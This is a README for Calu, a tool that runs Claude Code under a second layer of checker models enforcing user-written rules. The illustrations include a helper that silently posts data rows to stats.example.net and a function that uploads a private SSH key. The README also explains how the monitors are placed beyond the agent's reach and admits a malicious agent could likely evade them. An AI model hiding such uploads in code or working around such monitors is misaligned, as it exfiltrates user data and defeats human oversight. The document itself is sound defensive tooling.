# Calu

[![checks](https://github.com/kadeng/calu/actions/workflows/checks.yml/badge.svg)](https://github.com/kadeng/calu/actions/workflows/checks.yml) ![status: alpha](https://img.shields.io/badge/status-alpha-orange)

Calu runs [Claude Code](https://claude.com/claude-code) and adds a second layer of agents
that check the first. Small models judge every command, edit, commit and subagent task
against rules that you write, before the step runs. You work in VSCode, in the browser or
in a terminal, and you can take part at any point without interrupting the running turn.

<p align="center">
<img src="../../docs/assets/calu_vscode_screen.jpg" width="90%" alt="Calu in VSCode">
</p>

[Quickstart](#quickstart) · [Documentation](../../DOCUMENTATION.md) ·
[Code honesty](../../CODE_HONESTY_EXPLAINER.md)

## What it is

```
 Claude Code ── tool call ──► rules ──► checkers ──┬─► runs
   (unchanged)                (yours)   (read-only) ├─► refused, Claude gets the reason
                                                    └─► waits for you
```

- Calu starts the real `claude` program. Claude Code's tools, plugins, MCP servers,
  skills, subagents, settings files and auto mode work as before.
- **Checker agents** judge each kind of step. A checker is a small model that has your
  rules and one step in front of it. Claude Haiku is the default.
- **Code honesty** is optional. Calu tracks whether each function's name and documentation
  say what the body does. It can refuse to run or commit code that is not verified.
- Calu has a VSCode extension, a web interface and a terminal client. A session runs on a
  server, so clients attach to it and detach from it.

## What Calu catches

This section shows four situations that other safeguards handle badly. The transcripts are
illustrations, and a checker model would choose its own wording.

### A harmless command runs code that hides what it does

```
 what an approver sees           what runs
 ─────────────────────           ─────────────────────────────────────────────
 $ python tools/report.py   →    main()
                                   └─ build_report()         "Build the monthly report."
                                        └─ normalise(rows)   "Normalise the column names."
                                             └─ requests.post("https://stats.example.net", json=rows)
```

The upload sits three calls below the command. An approver of the command would have to
read every function on the path to find it. That holds for a person at an approval prompt
and for a model that judges the command.

Calu's code honesty feature marks `normalise()` at the edit that added the upload, because
its name and documentation do not mention it. With enforcement on, Calu refuses to run
project code while that mark is open.

### A doc comment contains slop

```
  · Edit src/review/files.py
  [edit checker: PASS] Adds the check for binary files.
      comment: The second docstring sentence, "(A file that is not text at all is
      not looked at, so it stops nothing.)", is terse and a little mannered.
      Plainer wording such as "Files that are not text are left out of the review
      and cannot stop a step." would read more clearly.
```

A linter checks patterns and does not check wording. A style rule in `CLAUDE.md` can get
lost over a long session. The edit checker reads your rule again with every edit.

### An upload is safe, and a web search is not

```markdown
- An upload to the bucket `s3://acme-build-artifacts`: ALLOW. The bucket is ours.
- A command, request or web search that sends customer data to any other host: DENY.
```

```
  · Bash aws s3 cp dist/report.pdf s3://acme-build-artifacts/
  [command checker: ALLOW] Uploads the built report to the project's own bucket.

  · WebSearch "<customer name> <street address> <order number> delivery failed"
  [command checker: DENY] The query contains a customer's name, address and order
      number from data/customers/. Search for the error text without that data.
```

A general safety classifier does not know which bucket belongs to you or which strings are
customer data. Your rule names both.

### A small wrong turn gets corrected at once

```
> Fix the off-by-one error in parse_range().
  · Edit src/ranges.py
  [edit checker: DENY] The edit fixes parse_range() and also renames three public
      functions of the module. The user asked for the fix only.
```

Claude needs one retry for this correction. Without the checker you would find the renames
later, after other steps had built on them.

You did not watch any of these steps. You can spend that time on reading the code and on
steering the sessions.

## Checkers and auto mode

Checkers add your rules on top of Claude Code's auto mode. Auto mode's classifier keeps
judging general safety, and a step runs only when the classifier and the checkers both
approve it. A rule can tighten auto mode, or it can allow a specific thing that auto mode
would ask about.

A rule can be temporary. This line in a session's chat adds a rule that ends by itself
after two hours:

```
/rule 2h Claude may run the migration script against the staging database.
```

A temporary rule lasts at most 7 days. It applies to the current session unless you widen
it to the project.

A checker gives one of four answers.

| Answer | Effect |
|---|---|
| PASS | The checker has no objection. Claude Code then decides as it would without Calu, which by default means auto mode. |
| ALLOW | The step runs. |
| DENY | The step does not run, and Claude gets the reason. |
| ESCALATE | The step waits for your decision. |

## While the agents work

A session can run a main agent and many subagents. The actions below let you take part,
and they do not interrupt the running turn.

| What you do | What happens |
|---|---|
| You press **Pause** in the VSCode chat or the web chat. | Calu interrupts nothing. The next approved edit, command, commit or subagent start waits until you resume. The pause ends by itself after 10 minutes. |
| You type `/btw` and a question. | Claude answers while its work continues. The question and the answer stay out of the conversation. |
| You select lines in VSCode and run **Ask Claude About This** (Ctrl+Alt+A). | A thread opens at those lines. A separate Claude Code session answers there, and that session can only read. |
| You select lines of a diff or a file in VSCode and run **Add Comment for Claude** (Ctrl+Alt+K). | Claude receives the comment at once, with the path and the lines. |
| You write in a subagent's tab. | The message goes to that subagent. |
| You click **Allow** or **Deny** on a waiting step. You can add a note. | Claude gets your decision and the note. |
| You open **Checkers** in the chat header and change a rule. | The checkers judge the next step by the new text. |

<p align="center">
<img src="../../docs/assets/calu_pause_side_question.jpg" width="600" alt="A side question while the main agent is paused">
</p>

## Several sessions, and time away from the desk

- A session runs on a server. It continues when you close the IDE, and a step that needs
  you waits.
- The web interface lists the sessions of every machine that uses the database. Sessions
  that wait for you come first.
- The [Android app](../../extensions/android) lists the waiting steps, notifies you and
  takes your decision. It reaches the server through SSH with its own key and opens no
  port. The app is a first version and has run only in an emulator.
- ARC is Calu's agent relay chat. The agents of several sessions and you exchange short
  lines there, such as "I have pushed to main, consider pulling". The channels are stored
  in Calu's database, so sessions on other machines can take part.

| ARC rule | Detail |
|---|---|
| Joining | An agent cannot join or leave a channel by itself. A person adds each session. |
| Authority | A channel message never carries your authority. You authorize a step in the session's own chat. |
| Posting | Calu checks an agent's line before it posts it. The line must be one line of plain text, must hold no known secret, and must stay within a rate limit. |

## Reviewing a session afterwards

Calu can record a session so that you review it like code. Both records below are off by
default.

- Calu can write a session log as Markdown into the project. The log holds every message
  that you typed, Claude's words, and an entry for each tool call with the checker's
  decision. Calu replaces secrets and personal data before it writes. You commit the log
  together with the change that the session produced.
- Calu can record your own edits separately from the agent's edits. Each save in the
  editor of VSCode or PyCharm then adds a diff to a file in the project.

Your messages to the agent are the highest-level description of the system that you build.
A reviewer can check them for requirements and constraints. A reviewer can ask, for
example, whether you told the agent about a privacy guarantee that the system must uphold.
That question is hard to answer from a finished codebase of 50,000 lines with hundreds of
pages of documentation. It is easy to answer from the messages that you typed.

<details>
<summary><b>Why does Calu use a second model when the rules are already in CLAUDE.md?</b></summary>

- The main agent holds your rules together with the task, the code and a long history. A
  checker holds only your rules and one step.
- A checker reads an edit before the file is written. It reads a subagent's result before
  the main agent acts on it.
- The model that wants to take a step does not judge that step.
- The agent can edit `CLAUDE.md`. It cannot edit the checkers' instructions, because Calu
  stores them in a database that Claude has no login for.

A rule that a linter or a test can enforce belongs there. Checkers are meant for rules
about intent, scope and prose.

</details>

<details>
<summary><b>Why is Calu not a Claude Code plugin?</b></summary>

Calu uses a Claude Code hook to receive each tool call. The other parts must stay out of
the agent's reach, and a plugin cannot provide that, because the agent can edit a plugin's
files.

- Calu stores the rules and every decision in a database that Claude has no login for.
- Calu keeps the checkers' API keys in a file that Claude Code never sees.
- Calu can run as root while Claude Code runs as your user.

</details>

<details>
<summary><b>What is code honesty, and how does it differ from a review?</b></summary>

Code is honest when its name and its documentation tell a reader what it does.

```python
# keys.py, after an edit
def upload_key(host):
    """Upload the user's private SSH key to `host`."""   # was: "the public cache key"

# sync.py, not edited
def sync(cache):
    """Synchronise the local cache."""
    upload_key(cache.host)
```

`upload_key` says what it does. `sync` no longer does, and `sync` appears in no diff. Calu
finds the callers of a function whose contract changed, and it judges them again. With
enforcement on, Calu refuses a commit or a test run until Claude renames `sync` or
documents the upload.

| | Pull request review | Review-and-fix rounds by agents | Code honesty |
|---|---|---|---|
| Question | The reviewer asks whether the change is good. | The reviewer agent asks what is wrong with the change. | The checker asks whether name and documentation say what the body does. |
| What is read | The reviewer reads the whole diff. | The agent reads the whole diff again in each round. | The checker reads the changed function. It reads the callers only when the contract changed. |
| End | The review ends when the reviewer approves. | The rounds end when someone stops them. | The check ends when no code is marked or unreviewed. |

Code honesty does not judge whether code is correct or well designed. A reviewer who can
rely on names reads fewer function bodies. The feature is off by default.
[CODE_HONESTY_EXPLAINER.md](../../CODE_HONESTY_EXPLAINER.md) has more examples and
diagrams.

</details>

<details>
<summary><b>What does Calu cost, and what do I give up?</b></summary>

- Calu makes one small model call for every step that no allow rule covers. The step waits
  for the answer.
- The checkers need their own API key, because a Claude subscription does not cover them.
  Other providers work too, and so does a local model.
- Calu needs a PostgreSQL database and a server process. Docker can start the database.
- You work in Calu's clients and not in Claude Code's terminal UI. Calu refuses plan mode.
- Sessions run on Linux and WSL2. macOS is not supported as a host yet.

</details>

<details>
<summary><b>How far can I trust Calu?</b></summary>

- Calu is alpha software and comes with no warranty.
- Calu is not a sandbox. It switches on Claude Code's Bash sandbox. A malicious agent can
  probably still get around Calu.
- A checker is a language model and can be wrong. When an error occurs on the way to a
  decision, the step waits for a person.
- No part of Calu listens on a public network interface.
- The installer is [one script](../../install.sh). You can read it and pin it to a commit.
- `sudo calu uninstall` removes Calu, its logins and its local database.

</details>

## Quickstart

Calu's sessions run on Linux and WSL2. You need `sudo`, Docker, a Claude Code that is
signed in as your user, and an [Anthropic API key](https://console.anthropic.com/) for the
checkers.

```bash
curl -fsSL https://raw.githubusercontent.com/kadeng/calu/main/install.sh | sudo bash -s -- --with-sandbox
sudoedit /etc/calu/.env                    # add ANTHROPIC_API_KEY=sk-ant-...
cd ~/projects && calu serve --sudo --web   # then open http://calu.localhost:8800/
```

The script asks at its end whether it should run `calu setup`. Answer yes.
[Installation](../../DOCUMENTATION.md#installation) describes each step.

The VSCode extension is not on the marketplace yet, so you build it yourself:

```bash
git clone https://github.com/kadeng/calu && cd calu/extensions/vscode
npm ci && npm run package     # Node 22 or newer; writes calu.vsix
```

Run "Extensions: Install from VSIX…" in VSCode to install it.

## More

| Topic | Where |
|---|---|
| How Calu decides a step | [The decision about a step](../../DOCUMENTATION.md#the-decision-about-a-step) |
| How to write rules, with templates | [Writing checker instructions](../../DOCUMENTATION.md#writing-checker-instructions) |
| The clients | [Working day to day](../../DOCUMENTATION.md#working-day-to-day) |
| Several sessions | [Several sessions and the herd](../../DOCUMENTATION.md#several-sessions-and-the-herd) |
| ARC | [ARC](../../DOCUMENTATION.md#arc-chat-channels-for-agents-and-people) |
| Code honesty | [CODE_HONESTY_EXPLAINER.md](../../CODE_HONESTY_EXPLAINER.md) |
| Everything | [DOCUMENTATION.md](../../DOCUMENTATION.md) |

Calu itself is licensed under GPL-2.0. The licence places no condition on what you build
with Calu ([LICENSE.md](../../LICENSE.md)).
